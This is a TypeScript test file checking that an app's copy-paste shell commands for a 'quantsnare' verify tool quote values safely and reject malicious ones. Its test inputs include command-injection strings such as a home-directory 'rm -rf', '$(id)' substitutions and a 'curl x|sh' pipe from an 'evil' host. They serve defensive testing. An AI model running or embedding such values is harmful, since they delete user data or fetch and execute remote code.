import { describe, expect, it } from "vitest";
import { callApiCommand } from "./judgeDocs";
import { uvxVerifyCommand, verifyCommand } from "./round";
import { shQuote } from "./shell";

/* The visitor pastes these into a shell, and their values come from documents under audit. */
const KEY = "5DRtzzejJ2YVSa7D4BGjA56WJBSuG2McrRHyMAPJP2chu5Qm";
const INSTALL = 'uvx --from "git+https://github.com/1fakhri/quantsnare#subdirectory=subnet"';
const BAD_KEYS = ['x"; rm -rf ~; echo "', `${KEY}; id`, `${KEY}\nid`, "$(id)", "5Val", ""];

describe("copyable commands", () => {
  it("shQuote: POSIX single quotes, with embedded quotes closed and escaped", () => {
    expect(shQuote("a b")).toBe("'a b'");
    expect(shQuote("a'b")).toBe("'a'\\''b'");
  });

  it("local: no QS_NETWORK, and the document's URL is never echoed", () => {
    for (const network of ["ws://chain:9944", "local", "ws://127.0.0.1:9944/$(id)"]) {
      expect(uvxVerifyCommand(network, 7, KEY)).toBe(`${INSTALL} quantsnare verify --round '7' --validator '${KEY}'`);
    }
  });

  it("test and finney map to hard-coded values", () => {
    for (const network of ["test", "finney"]) {
      expect(uvxVerifyCommand(network, 7, KEY)).toBe(
        `QS_NETWORK='${network}' ${INSTALL} quantsnare verify --round '7' --validator '${KEY}'`,
      );
    }
  });

  it("any other network: no command", () => {
    for (const network of ["ws://evil:9944; curl x|sh", "wss://test.finney.opentensor.ai:443", "test; id", ""]) {
      expect(uvxVerifyCommand(network, 7, KEY)).toBeNull();
    }
  });

  it("a validator key that isn't SS58: no command anywhere", () => {
    for (const bad of BAD_KEYS) {
      expect(verifyCommand(7, bad)).toBeNull();
      expect(uvxVerifyCommand("test", 7, bad)).toBeNull();
      expect(callApiCommand(bad)).toBeNull();
    }
    expect(callApiCommand(KEY)).toContain(`--receiver '${KEY}'`);
  });
});
